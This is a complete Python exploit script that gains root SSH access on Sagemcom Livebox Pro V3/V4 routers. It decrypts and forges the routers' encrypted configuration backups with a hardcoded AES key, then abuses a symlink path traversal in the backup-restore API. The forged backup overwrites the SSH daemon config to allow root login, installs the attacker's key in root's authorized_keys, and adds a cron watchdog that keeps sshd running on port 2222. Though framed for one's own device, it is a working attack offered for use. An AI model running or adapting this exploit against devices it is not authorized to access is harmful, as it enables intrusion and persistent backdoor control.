#!/usr/bin/env python3
"""livebox_root.py - root SSH on a Sagemcom Livebox Pro (AEAD 10 restore bug).

Tested only on Livebox Pro V3 (SG91170048) and Livebox Pro V4 (SG91160118).

The script only uses the documented backup download API and the restoreFrom
path traversal bug in the configuration restore. It never writes to the
bootloader, IPL, UBI boot volumes, permanent_param or signed firmware volumes.

Requirements:
    Python 3.8+
    pip install pycryptodome

Usage:
    # Dry run: login, download current config, decrypt it, forge root backup.
    python livebox_root.py 192.168.1.17 --password ADMIN_PASSWORD \
        --pubkey ~/.ssh/id_rsa.pub --outdir out

    # Apply the forged backup (expected answer: XMO_INTERNAL_ERR).
    python livebox_root.py 192.168.1.17 --password ADMIN_PASSWORD \
        --pubkey ~/.ssh/id_rsa.pub --outdir out --apply

    # Apply and reboot through the API, then wait for SSH port 2222.
    python livebox_root.py 192.168.1.17 --password ADMIN_PASSWORD \
        --pubkey ~/.ssh/id_rsa.pub --outdir out --apply --reboot

Always use this on your own device. Keep a full backup of your box first.
"""

import argparse
import gzip
import hashlib
import io
import json
import os
import random
import socket
import struct
import sys
import tarfile
import time
import urllib.error
import urllib.parse
import urllib.request

MAGIC = b"AEAD 10\x00"
AD = b"default"
KEY = bytes.fromhex("7da25813dd9d7a153e60a028baddb288")

USER = "admin"
ROOT_MARKER = "ROOT_BACKUP_OK"

TAR_ENTRIES = [
    ("tmp/www/download/filestozip", True),
    ("tmp/www/download/filestozip/customer", True),
    ("tmp/www/download/filestozip/customer/ringback", True),
    ("tmp/www/download/filestozip/customer/ringback/user", True),
    ("tmp/www/download/filestozip/customer/ringback/trunk", True),
    ("tmp/www/download/filestozip/customer/Moh", True),
    ("tmp/www/download/filestozip/customer/IVR", True),
    ("tmp/www/download/filestozip/backup-cfg.xml.user", False),
]
MTIME = 1514772560


def md5_hex(text):
    return hashlib.md5(text.encode()).hexdigest()


def aes_ctr(key, iv, data):
    try:
        from Crypto.Cipher import AES
        from Crypto.Util import Counter
    except ImportError:
        raise SystemExit("pycryptodome is required: pip install pycryptodome")
    ctr = Counter.new(128, initial_value=int.from_bytes(iv, "big"))
    return AES.new(key, AES.MODE_CTR, counter=ctr).decrypt(data)


def decrypt_aead10(data):
    if data[:8] != MAGIC:
        raise ValueError("unexpected backup magic: %r" % (data[:8],))
    if len(data) < 48:
        raise ValueError("file too short")
    total, adlen = struct.unpack(">II", data[8:16])
    iv = data[16:32]
    mac = data[32:48]
    ad = data[48:48 + adlen]
    ct = data[48 + adlen:]
    want = hashlib.sha256(data[:0x20] + KEY + ad + ct).digest()[:16]
    if mac != want:
        raise ValueError("AEAD MAC mismatch")
    if total != len(data):
        raise ValueError("AEAD size mismatch: header=%d file=%d" % (total, len(data)))
    return aes_ctr(KEY, iv, ct)


def encrypt_aead10(plaintext, iv=None):
    if iv is None:
        iv = os.urandom(16)
    ct = aes_ctr(KEY, iv, plaintext)
    adlen = len(AD)
    total = 0x30 + adlen + len(ct)
    head = MAGIC + struct.pack(">II", total, adlen) + iv
    mac = hashlib.sha256(head + KEY + AD + ct).digest()[:16]
    return head + mac + AD + ct


def build_tar(xml_bytes, extra):
    buf = io.BytesIO()
    tf = tarfile.open(fileobj=buf, mode="w", format=tarfile.USTAR_FORMAT)
    for name, is_dir in TAR_ENTRIES:
        ti = tarfile.TarInfo(name)
        ti.uid = ti.gid = 0
        ti.uname = ti.gname = "root"
        ti.mtime = MTIME
        if is_dir:
            ti.type = tarfile.DIRTYPE
            ti.mode = 0o755
            ti.size = 0
            tf.addfile(ti)
        else:
            ti.mode = 0o644
            ti.size = len(xml_bytes)
            tf.addfile(ti, io.BytesIO(xml_bytes))
    for item in extra:
        name, content = item[0], item[1]
        kind = item[2] if len(item) > 2 else None
        fmode = item[3] if len(item) > 3 else None
        ti = tarfile.TarInfo(name)
        ti.uid = ti.gid = 0
        ti.uname = ti.gname = "root"
        ti.mtime = MTIME
        if kind == "symlink":
            ti.type = tarfile.SYMTYPE
            ti.linkname = content.decode() if isinstance(content, bytes) else content
            ti.mode = 0o777
            ti.size = 0
            tf.addfile(ti)
        elif content is None:
            ti.type = tarfile.DIRTYPE
            ti.mode = fmode if fmode is not None else 0o755
            ti.size = 0
            tf.addfile(ti)
        else:
            ti.mode = fmode if fmode is not None else 0o644
            ti.size = len(content)
            tf.addfile(ti, io.BytesIO(content))
    tf.close()
    raw = buf.getvalue()
    end = len(raw.rstrip(b"\x00"))
    end = ((end + 511) // 512) * 512
    return raw[:end + 1024]


def forge_root_backup(xml_bytes, pubkey):
    sshd_config = b"""Protocol 2
HostKey /etc/ssh/ssh_host_rsa_key
HostKey /etc/ssh/ssh_host_dsa_key
AuthorizedKeysFile .ssh/authorized_keys
UsePrivilegeSeparation no
Subsystem sftp /usr/lib/sftp-server
PermitRootLogin yes
PubkeyAuthentication yes
PasswordAuthentication yes
AllowUsers root supportssh
MaxAuthTries 6
Port 22
Port 2222
"""
    crontab = b"* * * * * /bin/sh /etc/root_watchdog.sh\n"
    watchdog = b"""#!/bin/sh
if ! netstat -lnt 2>/dev/null | grep -q ':2222 '; then
  mkdir -p /var/run/sshd /var/empty
  chmod 755 /var/empty
  /usr/sbin/sshd -D -e -p 2222 > /tmp/sshd_boot.log 2>&1 &
fi
"""
    base = "tmp/www/download/filestozip/customer"
    extras = [
        (base + "/dlink_etc", "/etc", "symlink"),
        (base + "/dlink_etc/crontabs/root", crontab, None, 0o644),
        (base + "/dlink_etc/root_watchdog.sh", watchdog, None, 0o755),
        (base + "/dlink_etc/root_backup_marker.txt", (ROOT_MARKER + "\n").encode(), None, 0o644),
        (base + "/dlink_etc/ssh/sshd_config", sshd_config, None, 0o600),
        (base + "/dlink_root", "/root", "symlink"),
        (base + "/dlink_root/.ssh", None, None, 0o700),
        (base + "/dlink_root/.ssh/authorized_keys", pubkey, None, 0o600),
        (base + "/bad", "/no_such_dir_zz", "symlink"),
        (base + "/bad/x", b"x", None, 0o644),
    ]
    tar_bytes = build_tar(xml_bytes, extras)
    gz = gzip.compress(tar_bytes, compresslevel=9, mtime=0)
    return encrypt_aead10(gz)


def self_check_root_backup(blob, expected_xml):
    pt = decrypt_aead10(blob)
    if pt[:2] == b"\x1f\x8b":
        pt = gzip.decompress(pt)
    tf = tarfile.open(fileobj=io.BytesIO(pt))
    names = tf.getnames()
    if "tmp/www/download/filestozip/backup-cfg.xml.user" not in names:
        raise ValueError("forged tar is missing backup-cfg.xml.user")
    for needed in (
        "tmp/www/download/filestozip/customer/dlink_etc/ssh/sshd_config",
        "tmp/www/download/filestozip/customer/dlink_etc/crontabs/root",
        "tmp/www/download/filestozip/customer/dlink_root/.ssh/authorized_keys",
        "tmp/www/download/filestozip/customer/bad",
        "tmp/www/download/filestozip/customer/bad/x",
    ):
        if needed not in names:
            raise ValueError("forged tar is missing %s" % needed)
    got = tf.extractfile("tmp/www/download/filestozip/backup-cfg.xml.user").read()
    if got != expected_xml:
        raise ValueError("forged backup config mismatch")
    return names


class LiveboxClient:
    def __init__(self, host, password, user=USER, timeout=20):
        self.host = host
        self.password = password
        self.user = user
        self.timeout = timeout
        self.url = "http://%s/cgi/json-req" % host
        self.md5pass = md5_hex(password)
        self.sid = "0"
        self.nonce = ""
        self.rid = 0

    def _request(self, actions, upload_part=None):
        req_id = self.rid
        cnonce = random.randint(0, 2000000000)
        ha1 = md5_hex("%s:%s:%s" % (self.user, self.nonce, self.md5pass))
        authkey = md5_hex("%s:%d:%d:JSON:/cgi/json-req" % (ha1, req_id, cnonce))
        body = {
            "request": {
                "id": req_id,
                "session-id": self.sid,
                "priority": True,
                "actions": actions,
                "cnonce": cnonce,
                "auth-key": authkey,
            }
        }
        reqstr = json.dumps(body)
        self.rid += 1

        if upload_part is not None:
            field, filename, blob = upload_part
            boundary = "----lbupload" + hashlib.md5(os.urandom(16)).hexdigest()
            parts = [
                ("--%s\r\nContent-Disposition: form-data; name=\"req\"\r\n\r\n" % boundary).encode(),
                reqstr.encode(),
                b"\r\n",
                ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
                 "Content-Type: application/octet-stream\r\n\r\n" % (boundary, field, filename)).encode(),
                blob,
                ("\r\n--%s--\r\n" % boundary).encode(),
            ]
            req = urllib.request.Request(
                "http://%s/cgi/upload" % self.host,
                data=b"".join(parts),
                headers={"Content-Type": "multipart/form-data; boundary=%s" % boundary},
            )
            timeout = 120
        else:
            data = urllib.parse.urlencode({"req": reqstr}).encode()
            req = urllib.request.Request(
                self.url,
                data=data,
                headers={"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
            )
            timeout = self.timeout

        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                raw = resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            detail = exc.read().decode("utf-8", "replace")
            raise RuntimeError("HTTP %s: %s" % (exc.code, detail[:1000]))
        try:
            return json.loads(raw)
        except ValueError:
            return {"raw": raw}

    def login(self):
        params = {
            "user": self.user,
            "password": self.password,
            "persistent": "true",
            "session-options": {
                "nss": [{"name": "ft", "uri": "http://orange.fr/data"}],
                "language": "ident",
                "context-flags": {"get-content-name": True, "local-time": True},
                "capability-depth": 2,
                "capability-flags": {
                    "name": True,
                    "default-value": False,
                    "restriction": True,
                    "description": False,
                },
                "time-format": "ISO_8601",
            },
        }
        reply = self._request([{"id": 0, "method": "logIn", "parameters": params}])
        try:
            action = reply["reply"]["actions"][0]
            if action.get("error", {}).get("code") != 16777238:
                raise RuntimeError("login action failed: %s" % json.dumps(action)[:1000])
            cb = action["callbacks"][0]["parameters"]
            self.sid = str(cb["id"])
            self.nonce = str(cb["nonce"])
        except (KeyError, IndexError, TypeError):
            raise RuntimeError("login failed: %s" % json.dumps(reply)[:1500])
        return reply

    def get_download_uri(self, filename):
        reply = self._request([{
            "id": 0,
            "method": "getDownloadURI",
            "xpath": "Device/DeviceInfo/VendorConfigFile",
            "parameters": {"FileName": filename},
        }])
        try:
            return reply["reply"]["actions"][0]["callbacks"][0]["parameters"]["uri"]
        except (KeyError, IndexError, TypeError):
            raise RuntimeError("getDownloadURI failed: %s" % json.dumps(reply)[:1500])

    def download(self, uri):
        url = uri if uri.startswith("http") else "http://%s%s" % (self.host, uri)
        with urllib.request.urlopen(url, timeout=60) as resp:
            return resp.read()

    def upload_restore(self, blob):
        reply = self._request(
            [{
                "id": 0,
                "method": "restoreFrom",
                "xpath": "Device/DeviceInfo/VendorConfigFile",
                "parameters": {"Source": "FILE", "FileName": "backupfile"},
            }],
            upload_part=("backupfile", "backup.bin", blob),
        )
        return json.dumps(reply, ensure_ascii=False)

    def reboot(self):
        try:
            reply = self._request([{
                "id": 0,
                "method": "reboot",
                "xpath": "Device",
                "parameters": {},
            }])
            return reply
        except Exception as exc:
            return {"error": str(exc)}


def extract_config_xml(plaintext):
    if plaintext[:2] == b"\x1f\x8b":
        plaintext = gzip.decompress(plaintext)
    tf = tarfile.open(fileobj=io.BytesIO(plaintext))
    for member in tf.getmembers():
        if member.name.endswith("backup-cfg.xml.user") or member.name.endswith("backup-cfg.xml"):
            return plaintext, member.name, tf.extractfile(member).read()
    raise ValueError("backup-cfg.xml.user not found in backup tar")


def port_open(host, port):
    sock = socket.socket()
    sock.settimeout(0.7)
    try:
        sock.connect((host, port))
        return True
    except Exception:
        return False
    finally:
        sock.close()


def main():
    ap = argparse.ArgumentParser(
        description="Root a Livebox Pro V3/V4 over the LAN using the backup restore vulnerability.")
    ap.add_argument("host", help="Livebox LAN IP address, for example 192.168.1.17")
    ap.add_argument("--password", required=True, help="admin web UI password")
    ap.add_argument("--pubkey", required=True, help="SSH public key file to authorize for root")
    ap.add_argument("--outdir", default="livebox-root-output",
                    help="directory for downloaded and forged files")
    ap.add_argument("--apply", action="store_true", help="upload and apply the forged root backup")
    ap.add_argument("--reboot", action="store_true", help="reboot via API and wait for SSH port 2222")
    ap.add_argument("--ssh-port", type=int, default=2222)
    ap.add_argument("--timeout", type=int, default=420, help="seconds to wait for SSH after reboot")
    args = ap.parse_args()

    os.makedirs(args.outdir, exist_ok=True)
    pub = open(args.pubkey, "rb").read().strip()
    if not pub:
        raise SystemExit("empty public key file")
    if not (pub.startswith(b"ssh-rsa ") or pub.startswith(b"ssh-ed25519 ")
            or pub.startswith(b"ecdsa-sha2-")):
        raise SystemExit("unsupported SSH public key format")
    if not pub.startswith(b"ssh-rsa "):
        print("Warning: old Livebox sshd versions are known to work with RSA keys. "
              "Use an ssh-rsa public key if the key is rejected.", file=sys.stderr)
    pub += b"\n"

    print("[1/4] Login to %s" % args.host)
    client = LiveboxClient(args.host, args.password)
    client.login()
    print("      session %s" % client.sid)

    print("[2/4] Download and decrypt current configuration backup")
    uri = client.get_download_uri("")
    raw_backup = client.download(uri)
    with open(os.path.join(args.outdir, "backup.bin"), "wb") as f:
        f.write(raw_backup)
    plain = decrypt_aead10(raw_backup)
    tar_bytes, xml_name, xml_bytes = extract_config_xml(plain)
    with open(os.path.join(args.outdir, "backup.tar"), "wb") as f:
        f.write(tar_bytes)
    with open(os.path.join(args.outdir, "backup-cfg.xml"), "wb") as f:
        f.write(xml_bytes)
    print("      backup.bin %d bytes, config %s %d bytes" % (len(raw_backup), xml_name, len(xml_bytes)))

    print("[3/4] Forge root backup")
    root_blob = forge_root_backup(xml_bytes, pub)
    self_check_root_backup(root_blob, xml_bytes)
    root_path = os.path.join(args.outdir, "root_backup.bin")
    with open(root_path, "wb") as f:
        f.write(root_blob)
    print("      %s (%d bytes), self-check OK" % (root_path, len(root_blob)))

    if not args.apply:
        print("[4/4] Dry run only. Use --apply to send the backup to the box.")
        print("      Nothing was written on the Livebox.")
        return 0

    print("[4/4] Upload restoreFrom (expected result: XMO_INTERNAL_ERR)")
    response = client.upload_restore(root_blob)
    if "XMO_NO_ERR" in response:
        print("UNEXPECTED SUCCESS: the overlay may be reset and the box may reboot.",
              file=sys.stderr)
        print(response[:2000], file=sys.stderr)
        return 2
    if "XMO_INTERNAL_ERR" not in response:
        print("Unexpected restore response:", file=sys.stderr)
        print(response[:3000], file=sys.stderr)
        return 3
    print("      aborted restore as expected, root files written in overlay")
    print("      expected files: /etc/ssh/sshd_config, /etc/crontabs/root,")
    print("      /etc/root_watchdog.sh, /etc/root_backup_marker.txt,")
    print("      /root/.ssh/authorized_keys")

    if args.reboot:
        print("Rebooting through API and waiting for port %d..." % args.ssh_port)
        client.reboot()
        start = time.time()
        while time.time() - start < args.timeout:
            if port_open(args.host, args.ssh_port):
                print("SSH port %d is open after %.0f s." % (args.ssh_port, time.time() - start))
                break
            time.sleep(3)
        else:
            print("Timeout waiting for SSH port. The box may still be booting; retry the SSH command.",
                  file=sys.stderr)
            return 4
    else:
        print("Reboot the box now (API reboot, web UI, or power cycle), then wait 2 to 5 minutes.")

    print("SSH command:")
    print("  ssh -i /path/to/private_key -p %d \\" % args.ssh_port)
    print("    -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa \\")
    print("    root@%s" % args.host)
    print("Check: id; cat /etc/root_backup_marker.txt")
    return 0


if __name__ == "__main__":
    sys.exit(main())
